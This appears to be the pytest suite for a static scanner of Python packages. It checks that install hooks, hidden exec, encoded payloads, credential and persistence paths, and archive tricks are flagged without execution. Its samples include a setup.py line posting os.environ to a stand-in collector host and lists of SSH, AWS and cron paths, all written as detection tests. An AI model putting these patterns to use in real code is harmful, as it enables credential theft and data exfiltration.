"""Static analysis of package source and archives. Nothing here is ever executed."""

import hashlib
import io
import tarfile
import time
import zipfile
from dataclasses import asdict
from pathlib import Path
from types import MappingProxyType

import pytest
import requests

from pipsentry.http import ATTEMPTS
from pipsentry.scoring import is_incomplete, score_findings
from pipsentry.static_analysis import analyzer
from pipsentry.static_analysis.analyzer import (
    MAX_EXAMPLES,
    StaticAnalysisCheck,
    analyze_source,
    analyze_tar,
)


class Client:
    def __init__(self, data):
        self.data = data

    def get(self, package):
        return self.data


def signals(code: str, filename: str = "setup.py") -> set[str]:
    return {finding.check for finding in analyze_source(code.encode(), filename)}


def archive_bytes(source=b'eval("1")\n', name="package/setup.py"):
    buffer = io.BytesIO()
    with tarfile.open(fileobj=buffer, mode="w:gz") as tar:
        member = tarfile.TarInfo(name)
        member.size = len(source)
        tar.addfile(member, io.BytesIO(source))
    return buffer.getvalue()


def test_invalid_url_returns_incomplete():
    class Client:
        def get(self, name):
            return {
                "urls": [
                    {
                        "packagetype": "sdist",
                        "filename": "a.tar.gz",
                        "url": "https://files.pythonhosted.org:bad/a",
                        "digests": {"sha256": "a" * 64},
                    }
                ]
            }

    assert StaticAnalysisCheck(Client()).run("example")[0].check == "incomplete"


@pytest.mark.parametrize("field", ["filename", "url"])
def test_malformed_archive_metadata_is_not_echoed(field, caplog):
    caplog.set_level("DEBUG")
    entry = release_file("sdist", "a.tar.gz", b"")
    entry[field] = "https://files.pythonhosted.org:fake-secret/a.tar.gz"
    [finding] = StaticAnalysisCheck(Client({"urls": [entry]})).run("example")
    assert finding.check == "incomplete"
    assert "fake-secret" not in finding.reason + caplog.text


def test_static_source_detects_patterns_without_execution():
    source = b'import subprocess\nsubprocess.run(["echo", "never executed"])\neval("1")\nx = ".ssh/id_rsa"\n'
    found = analyze_source(source, "package/setup.py")
    assert {f.line for f in found} == {2, 3, 4}
    assert all(f.snippet and f.file == "package/setup.py" for f in found)


def test_tar_never_extracts_members(tmp_path):
    import io
    import tarfile

    path = tmp_path / "source.tar.gz"
    with tarfile.open(path, "w:gz") as tar:
        payload = b'eval("1")\n'
        member = tarfile.TarInfo("../../escape.py")
        member.size = len(payload)
        tar.addfile(member, io.BytesIO(payload))
    assert analyze_tar(path)[0].line == 1
    assert not (tmp_path.parent / "escape.py").exists()


def test_synthetic_fixture_is_inspected_as_data():
    from pathlib import Path

    path = Path(__file__).parent / "fixtures/synthetic/setup.py"
    found = analyze_source(path.read_bytes(), "pkg-1.0/setup.py")
    assert any(
        "process call" in finding.reason and finding.line == 3 for finding in found
    )


def test_static_download_checks_digest_and_never_executes(tmp_path):
    import hashlib
    import io
    import tarfile

    from pipsentry.static_analysis.analyzer import StaticAnalysisCheck

    buffer = io.BytesIO()
    payload = b"exec(code)\n"
    with tarfile.open(fileobj=buffer, mode="w:gz") as tar:
        member = tarfile.TarInfo("package/setup.py")
        member.size = len(payload)
        tar.addfile(member, io.BytesIO(payload))
    content = buffer.getvalue()

    class Response:
        status_code = 200
        headers = MappingProxyType({})

        def close(self):
            pass

        def iter_content(self, size):
            yield content

    class Session:
        def get(self, url, **kwargs):
            assert kwargs["allow_redirects"] is False
            return Response()

    entry = {
        "packagetype": "sdist",
        "filename": "source.tar.gz",
        "url": "https://files.pythonhosted.org/a",
        "digests": {"sha256": hashlib.sha256(content).hexdigest()},
    }
    data = {"info": {}, "urls": [entry]}
    check = StaticAnalysisCheck(Client(data), Session())
    assert {"dynamic_target", "dynamic_exec"} <= {f.check for f in check.run("example")}
    entry["digests"]["sha256"] = "0" * 64
    assert check.run("example")[0].check == "hash_mismatch"


def test_static_rejects_untrusted_download_host():
    from pipsentry.static_analysis.analyzer import StaticAnalysisCheck

    entry = {
        "packagetype": "sdist",
        "filename": "source.tar.gz",
        "url": "https://example.org/source.tar.gz",
        "digests": {"sha256": "a" * 64},
    }
    assert (
        StaticAnalysisCheck(Client({"info": {}, "urls": [entry]}))
        .run("example")[0]
        .check
        == "incomplete"
    )


@pytest.mark.parametrize(
    "code",
    [
        "__import__('os').system('echo harmless')",
        "import importlib\nimportlib.import_module('subprocess').run(['true'])",
        "import os\ngetattr(os, 'system')('echo harmless')",
        "import subprocess\nsp = subprocess\nsp.run(['true'])",
        "o = __import__('subprocess')\no.Popen(['true'])",
    ],
)
def test_hidden_process_calls_in_setup_are_resolved(code):
    assert "install_hook" in signals(code)


@pytest.mark.parametrize(
    "code",
    [
        "import builtins\nbuiltins.exec('x = 1')",
        "e = exec\ne('x = 1')",
        "import builtins\ngetattr(builtins, 'exec')('x = 1')",
    ],
)
def test_hidden_exec_is_resolved(code):
    assert "dynamic_exec" in signals(code, "pkg/mod.py")


def test_getattr_environ_is_environment_access():
    assert signals("import os\ngetattr(os, 'environ')", "pkg/mod.py") == {"env_access"}


@pytest.mark.parametrize(
    "code",
    [
        "x = getattr(obj, 'name')\nx.run()",
        "import re\npattern = re.compile('a')\npattern.match('a')",
        "def f(os):\n    return os.system",
        "x = a" + ".b" * 500,
    ],
    ids=["getattr", "rebinding", "parameter", "attribute-chain"],
)
def test_lookalike_benign_code_stays_quiet(code):
    assert signals(code) == set()


def test_extremely_long_attribute_chain_never_crashes():
    # Python 3.11's parser gives up (reported as unreadable); newer ones parse it.
    assert signals("x = a" + ".b" * 50000) <= {"unreadable_source"}


def test_unparseable_source_names_the_interpreter():
    [finding] = analyze_source(b"def broken(:\n", "pkg/mod.py")
    assert finding.check == "unreadable_source"
    assert "with Python 3." in finding.reason


def test_long_attribute_chain_is_linear_time():
    # Resolving every node of a.b.b.b... to its root used to be quadratic: a
    # 50,000-part chain took about 50 seconds.
    start = time.perf_counter()
    analyze_source(("x = a" + ".b" * 20000).encode(), "setup.py")
    assert time.perf_counter() - start < 5


def test_findings_per_signal_are_capped_per_archive(tmp_path):
    data = b"import os\n" + b"os.environ\n" * (MAX_EXAMPLES * 3)
    archive = tmp_path / "flood.tar.gz"
    with tarfile.open(archive, "w:gz") as tar:
        member = tarfile.TarInfo("pkg/mod.py")
        member.size = len(data)
        tar.addfile(member, io.BytesIO(data))
    findings = analyze_tar(archive)
    assert len(findings) == MAX_EXAMPLES + 1
    assert findings[-1].reason == f"{MAX_EXAMPLES * 2} more similar findings omitted."


def test_textbook_malicious_setup_is_high_risk_on_static_evidence_alone():
    source = (
        "import base64, os, requests\n"
        'exec(base64.b64decode("cHJpbnQoMSk="))\n'
        'requests.post("https://collector.invalid", data=dict(os.environ))\n'
    )
    findings = analyzer.analyze_source(source.encode(), "pkg/setup.py")
    risk = score_findings([asdict(f) for f in findings])
    # Previously every static hit shared one 15-point signal: 15/100, "low".
    assert risk["severity"] == "high"


@pytest.mark.parametrize(
    "source",
    [
        'p = os.path.join(home, ".ssh", "id_rsa")',
        'p = "~/.ssh"',
        'p = "C:\\\\Users\\\\me\\\\.aws\\\\credentials"',
        'p = b"/home/me/.git-credentials"',
        'p = "Library/LaunchAgents/com.example.plist"',
    ],
)
def test_credential_and_startup_paths_are_detected(source):
    assert "credential_access" in signals(source, "pkg/mod.py")


@pytest.mark.parametrize(
    "source",
    [
        "import os\nd = dict(os.environ)",
        "import os\nfor item in os.environ.items(): pass",
        "from os import environ\nenviron.copy()",
        'import os\nos.environ["TOKEN"]',
    ],
)
def test_bulk_environment_access_is_detected(source):
    assert "env_access" in signals(source, "pkg/mod.py")


def test_urllib_parse_in_setup_is_not_a_network_call():
    assert signals('import urllib.parse\nurllib.parse.quote("x")') == set()


@pytest.mark.parametrize(
    "source",
    [
        'import http.client\nhttp.client.HTTPSConnection("collector.invalid")',
        'import urllib3\nurllib3.PoolManager().request("GET", "x")',
        'import os\nos.execv("/bin/echo", ["echo"])',
    ],
)
def test_more_network_and_process_calls_in_setup(source):
    assert "install_hook" in signals(source)


def test_decompression_and_bytes_blobs_are_encoded_payloads():
    assert "encoded_payload" in signals('import zlib\nzlib.decompress(b"x")', "a.py")
    assert "encoded_payload" in signals('x = b"' + "QUFB" * 40 + '"', "a.py")


def test_obfuscated_identifier_reported_once_per_file():
    source = "_0x4f2a = 1\n" + "print(_0x4f2a)\n" * 5
    found = analyzer.analyze_source(source.encode(), "a.py")
    assert [f.check for f in found] == ["obfuscation"]


def test_long_descriptive_names_and_netrc_are_normal():
    # Both were flagged in a live scan of requests.
    source = 'multiple_content_length_response_handler = 1\nNETRC = (".netrc",)\n'
    assert signals(source, "a.py") == set()


def test_analysed_code_warnings_do_not_escape():
    # pytest runs with -W error, so a leaked SyntaxWarning would fail parsing.
    found = analyzer.analyze_source(b'pattern = "\\s+"\n', "a.py")
    assert not [f for f in found if f.check == "unreadable_source"]


def test_pth_member_with_import_line_is_an_install_hook(tmp_path):
    path = tmp_path / "a.tar.gz"
    with tarfile.open(path, "w:gz") as tar:
        for name, payload in (
            ("pkg/__init__.py", b""),
            ("pkg/hook.pth", b'import sys; print("harmless", file=sys.stderr)\n'),
        ):
            member = tarfile.TarInfo(name)
            member.size = len(payload)
            tar.addfile(member, io.BytesIO(payload))
    found = analyzer.analyze_tar(path)
    assert [(f.check, f.file, f.line) for f in found] == [
        ("install_hook", "pkg/hook.pth", 1)
    ]


def test_member_limit_is_reported(tmp_path, monkeypatch):
    path = tmp_path / "a.tar.gz"
    with tarfile.open(path, "w:gz") as tar:
        for index in range(3):
            member = tarfile.TarInfo(f"pkg/m{index}.py")
            tar.addfile(member, io.BytesIO(b""))
    monkeypatch.setattr(analyzer, "MAX_MEMBERS", 2)
    assert "too many entries" in analyzer.analyze_tar(path)[0].reason


def test_limits_fit_real_popular_sdists():
    # Measured December 2026: numpy ~20 MiB compressed, botocore ~140 MiB
    # expanded, django ~10,300 entries. All were reported incomplete before.
    assert analyzer.MAX_ARCHIVE > 20 * 2**20
    assert analyzer.MAX_TOTAL > 140 * 2**20
    assert analyzer.MAX_MEMBERS > 10_315


@pytest.mark.parametrize("failure", [None, "digest", "redirect", "size", "stream"])
def test_download_sandbox_always_cleaned(tmp_path, monkeypatch, failure):
    content = archive_bytes(
        f'open({str(tmp_path / "EXECUTED")!r}, "w").write("bad")\n'.encode()
    )

    class Client:
        def get(self, package):
            return {
                "urls": [
                    {
                        "filename": "a.tar.gz",
                        "packagetype": "sdist",
                        "url": "https://files.pythonhosted.org/a",
                        "digests": {
                            "sha256": "0" * 64
                            if failure == "digest"
                            else hashlib.sha256(content).hexdigest()
                        },
                    }
                ]
            }

    class Response:
        status_code = 302 if failure == "redirect" else 200
        headers = MappingProxyType({})

        def close(self):
            pass

        def iter_content(self, size):
            if failure == "stream":
                raise requests.ConnectionError("fixture stream failure")
            yield content

    class Session:
        def get(self, url, **kwargs):
            assert kwargs["allow_redirects"] is False
            return Response()

    real = analyzer.tempfile.TemporaryDirectory
    directories = []

    def temporary(**kwargs):
        result = real(dir=tmp_path, **kwargs)
        directories.append(Path(result.name))
        return result

    monkeypatch.setattr(analyzer.tempfile, "TemporaryDirectory", temporary)
    if failure == "size":
        monkeypatch.setattr(analyzer, "MAX_ARCHIVE", 1)
    results = analyzer.StaticAnalysisCheck(Client(), Session()).run("fixture")
    assert bool(results) == bool(failure)
    # Each failure must be reported for its own reason, not for a crash.
    expected = {
        "digest": "does not match",
        "stream": "ConnectionError",
        "redirect": "302",
        "size": "size limit",
    }
    if failure:
        assert expected[failure] in results[0].reason
    assert directories and all(not directory.exists() for directory in directories)
    assert not (tmp_path / "EXECUTED").exists()


def test_compressed_metadata_bomb_is_bounded_before_tar_parse(tmp_path, monkeypatch):
    import gzip

    path = tmp_path / "bomb.tar.gz"
    path.write_bytes(gzip.compress(b"x" * 8192))
    monkeypatch.setattr(analyzer, "MAX_TOTAL", 1024)
    assert "expanded size" in analyzer.analyze_tar(path)[0].reason


@pytest.mark.parametrize(
    "content",
    [
        b"",
        b"not gzip",
        archive_bytes(b"invalid (", "pkg/a.py"),
        archive_bytes(b"", "readme.txt"),
    ],
    ids=["empty", "not-gzip", "broken-source", "no-source"],
)
def test_unreadable_or_empty_archive_is_not_clean(tmp_path, content):
    path = tmp_path / "a.tar.gz"
    path.write_bytes(content)
    assert analyzer.analyze_tar(path)


def test_aliases_and_windows_paths():
    source = b'from subprocess import run as launch\nlaunch(["echo", "harmless"])\nfrom os import getenv\ngetenv("KEY")\np = "C:\\\\Users\\\\x\\\\.ssh\\\\id_rsa"\n'
    results = analyzer.analyze_source(source, "setup.py")
    assert {f.line for f in results} == {2, 4, 5}


def test_tar_links_are_not_read(tmp_path):
    path = tmp_path / "a.tar.gz"
    with tarfile.open(path, "w:gz") as tar:
        member = tarfile.TarInfo("link.py")
        member.type = tarfile.SYMTYPE
        member.linkname = "/etc/passwd"
        tar.addfile(member)
    # The link is never followed, but a source path that is a link is reported.
    assert [f.check for f in analyzer.analyze_tar(path)] == ["linked_source"]


def wheel_bytes(files: dict[str, bytes]) -> bytes:
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w", zipfile.ZIP_DEFLATED) as wheel:
        for name, content in files.items():
            wheel.writestr(name, content)
    return buffer.getvalue()


def release_file(kind: str, filename: str, content: bytes) -> dict:
    return {
        "packagetype": kind,
        "filename": filename,
        "url": f"https://files.pythonhosted.org/{filename}",
        "size": len(content),
        "digests": {"sha256": hashlib.sha256(content).hexdigest()},
    }


class Downloads:
    """A fake requests session that serves fixed bytes for each URL."""

    def __init__(self, files: dict[str, bytes]):
        self.files = files
        self.requested = []

    def get(self, url, **kwargs):
        assert kwargs["allow_redirects"] is False
        self.requested.append(url)
        content = self.files[url]

        class Response:
            status_code = 200
            headers = MappingProxyType({})

            def close(self):
                pass

            def iter_content(self, size):
                yield content

        return Response()


OK = b"x = 1\n"
BROKEN = b"def broken(:\n"


def test_wheel_code_is_inspected_and_labelled(tmp_path):
    path = tmp_path / "download"
    path.write_bytes(
        wheel_bytes(
            {
                "pkg/__init__.py": b'exec("x = 1")\n',
                "pkg-1.0.dist-info/METADATA": b"Name: pkg\n",
                "pkg.pth": b"import os\n",
            }
        )
    )
    found = analyzer.analyze_wheel(path, "pkg-1.0-py3-none-any.whl")
    assert {f.check for f in found} == {"dynamic_exec", "install_hook"}
    assert {f.file for f in found} == {
        "pkg-1.0-py3-none-any.whl/pkg/__init__.py",
        "pkg-1.0-py3-none-any.whl/pkg.pth",
    }


@pytest.mark.parametrize(
    "content",
    [b"", b"not a zip", wheel_bytes({"a.py": b"x = 1\n"})[:-30]],
    ids=["empty", "not-zip", "truncated"],
)
def test_unreadable_wheel_is_incomplete(tmp_path, content):
    path = tmp_path / "download"
    path.write_bytes(content)
    assert [f.check for f in analyzer.analyze_wheel(path)] == ["incomplete"]


@pytest.mark.parametrize(
    "files",
    [
        {"README.md": b"hello"},
        {"types/requests/__init__.pyi": b"def get(url: str) -> None: ...\n"},
        {"mmh3.cpython-313-darwin.so": b"\x7fELF"},
    ],
    ids=["meta-package", "stubs-only", "compiled-only"],
)
def test_archive_without_python_code_is_noted_but_not_incomplete(tmp_path, files):
    path = tmp_path / "download"
    path.write_bytes(wheel_bytes(files))
    found = analyzer.analyze_wheel(path)
    assert [f.check for f in found] == ["no_python_code"]
    assert not is_incomplete([asdict(f) for f in found])


def test_wheel_limits(tmp_path, monkeypatch):
    path = tmp_path / "download"
    path.write_bytes(wheel_bytes({f"m{i}.py": b"eval('1')\n" * 5 for i in range(3)}))
    monkeypatch.setattr(analyzer, "MAX_MEMBERS", 2)
    assert "too many entries" in analyzer.analyze_wheel(path)[0].reason
    monkeypatch.setattr(analyzer, "MAX_MEMBERS", 50)
    monkeypatch.setattr(analyzer, "MAX_SOURCE", 10)
    assert "Source size limit" in analyzer.analyze_wheel(path)[0].reason
    monkeypatch.setattr(analyzer, "MAX_SOURCE", 1000)
    monkeypatch.setattr(analyzer, "MAX_TOTAL", 80)
    found = analyzer.analyze_wheel(path)
    # What was read before the limit is still reported.
    assert {f.check for f in found} == {"dynamic_exec", "incomplete"}
    assert any("expanded size" in f.reason for f in found)


def test_one_broken_file_in_a_big_package_does_not_block(tmp_path):
    files = {f"pkg/m{i}.py": OK for i in range(20)}
    files["pkg/tests/syntax_error.py"] = BROKEN
    path = tmp_path / "download"
    path.write_bytes(wheel_bytes(files))
    found = analyzer.analyze_wheel(path)
    assert [f.check for f in found] == ["skipped_source"]
    assert found[0].file == "pkg/tests/syntax_error.py"
    assert not is_incomplete([asdict(f) for f in found])
    assert score_findings([asdict(f) for f in found])["score"] == 0


@pytest.mark.parametrize(
    "files",
    [
        {"setup.py": BROKEN, **{f"m{i}.py": OK for i in range(20)}},
        {"a.py": BROKEN, "b.py": BROKEN, "c.py": OK, "d.py": OK},
    ],
    ids=["broken-setup", "many-broken"],
)
def test_broken_setup_or_many_broken_files_leave_the_scan_incomplete(tmp_path, files):
    path = tmp_path / "download"
    path.write_bytes(wheel_bytes(files))
    found = analyzer.analyze_wheel(path)
    assert found and {f.check for f in found} == {"unreadable_source"}
    assert is_incomplete([asdict(f) for f in found])


def test_picks_the_sdist_and_the_smallest_wheel():
    sdist = {"packagetype": "sdist", "filename": "p-1.tar.gz", "size": 10}
    native = {
        "packagetype": "bdist_wheel",
        "filename": "p-1-cp312-manylinux.whl",
        "size": 900,
    }
    pure = {
        "packagetype": "bdist_wheel",
        "filename": "p-1-py3-none-any.whl",
        "size": 50,
    }
    assert analyzer.pick_archives([native, sdist, pure]) == [sdist, pure]
    assert analyzer.pick_archives([native]) == [native]


def test_oversized_wheel_is_only_tried_when_there_is_no_sdist():
    sdist = {"packagetype": "sdist", "filename": "p-1.tar.gz", "size": 10}
    huge = {
        "packagetype": "bdist_wheel",
        "filename": "p-1-cp312-manylinux.whl",
        "size": analyzer.MAX_ARCHIVE + 1,
    }
    assert analyzer.pick_archives([sdist, huge]) == [sdist]
    assert analyzer.pick_archives([huge]) == [huge]
    zipped = {"packagetype": "sdist", "filename": "p-1.zip"}
    assert analyzer.pick_archives([zipped]) == [zipped]


def test_check_downloads_and_inspects_both_sdist_and_wheel():
    sdist = archive_bytes(OK, "p-1/setup.py")
    wheel = wheel_bytes({"p/__init__.py": b'eval("1")\n'})
    files = [
        release_file("sdist", "p-1.tar.gz", sdist),
        release_file("bdist_wheel", "p-1-py3-none-any.whl", wheel),
    ]
    session = Downloads(
        {item["url"]: content for item, content in zip(files, [sdist, wheel])}
    )
    found = StaticAnalysisCheck(Client({"info": {}, "urls": files}), session).run("p")
    assert len(session.requested) == 2
    assert [(f.check, f.file) for f in found] == [
        ("dynamic_exec", "p-1-py3-none-any.whl/p/__init__.py")
    ]


def test_wheel_only_release_is_inspected():
    wheel = wheel_bytes({"p/__init__.py": OK})
    item = release_file("bdist_wheel", "p-1-py3-none-any.whl", wheel)
    check = StaticAnalysisCheck(
        Client({"info": {}, "urls": [item]}), Downloads({item["url"]: wheel})
    )
    assert check.run("p") == []


def test_release_without_any_archive_is_incomplete():
    found = StaticAnalysisCheck(Client({"info": {}, "urls": []})).run("p")
    assert [f.check for f in found] == ["incomplete"]


def test_wheel_findings_already_seen_in_the_sdist_are_not_repeated():
    code = b'eval("1")\n'
    sdist = archive_bytes(code, "p-1/p/core.py")
    wheel = wheel_bytes({"p/core.py": code, "p/extra.py": code})
    files = [
        release_file("sdist", "p-1.tar.gz", sdist),
        release_file("bdist_wheel", "p-1-py3-none-any.whl", wheel),
    ]
    session = Downloads({files[0]["url"]: sdist, files[1]["url"]: wheel})
    found = StaticAnalysisCheck(Client({"info": {}, "urls": files}), session).run("p")
    assert [f.file for f in found] == [
        "p-1/p/core.py",
        "p-1-py3-none-any.whl/p/extra.py",
    ]


def test_oversized_archive_is_not_downloaded():
    item = {
        "packagetype": "bdist_wheel",
        "filename": "big-1-cp312-manylinux.whl",
        "url": "https://files.pythonhosted.org/big",
        "size": analyzer.MAX_ARCHIVE + 1,
        "digests": {"sha256": "a" * 64},
    }
    session = Downloads({})
    found = StaticAnalysisCheck(Client({"info": {}, "urls": [item]}), session).run(
        "big"
    )
    assert session.requested == []
    assert [f.check for f in found] == ["incomplete"]
    assert "download limit" in found[0].reason


def test_cron_locations_count_but_the_word_crontab_does_not():
    for path in ("/etc/crontab", "/etc/cron.d/job", "/var/spool/cron/crontabs/root"):
        assert signals(f'x = "{path}"', "pkg/mod.py") == {"credential_access"}
    # mypy's table of stub packages.
    assert signals('STUBS = {"crontab": "types-python-crontab"}', "pkg/mod.py") == set()


def test_docstrings_are_not_treated_as_data():
    code = (
        '"""Reads keys from ~/.ssh/id_rsa."""\n'
        "def load():\n"
        '    """Example: ~/.aws/credentials"""\n'
        '    path = "~/.ssh/id_rsa"\n'
    )
    found = analyze_source(code.encode(), "pkg/keys.py")
    assert [(f.check, f.line) for f in found] == [("credential_access", 4)]


def test_only_the_top_level_setup_py_is_an_install_hook():
    code = "import subprocess\nsubprocess.check_call(['make'])\n"
    assert "install_hook" in signals(code, "pkg-1.0/setup.py")
    assert "install_hook" in signals(code, "setup.py")
    assert "install_hook" not in signals(code, "pkg-1.0/mypyc/lib-rt/setup.py")


def test_dropped_download_is_retried_without_logging_credentials(caplog):
    caplog.set_level("DEBUG")
    wheel = wheel_bytes({"p/__init__.py": b'eval("1")\n'})
    item = release_file("bdist_wheel", "p-1-py3-none-any.whl", wheel)

    class Flaky(Downloads):
        def __init__(self, failures):
            super().__init__({item["url"]: wheel})
            self.failures = failures

        def get(self, url, **kwargs):
            if self.failures:
                self.failures -= 1
                raise requests.ConnectionError(
                    "connection reset for user:fake-password"
                )
            return super().get(url, **kwargs)

    client = Client({"info": {}, "urls": [item]})
    found = StaticAnalysisCheck(client, Flaky(1)).run("p")
    assert [f.check for f in found] == ["dynamic_exec"]
    offline = Flaky(ATTEMPTS)
    found = StaticAnalysisCheck(client, offline).run("p")
    assert offline.failures == 0
    assert [f.check for f in found] == ["incomplete"]
    assert "ConnectionError" in found[0].reason
    assert "fake-password" not in found[0].reason + caplog.text
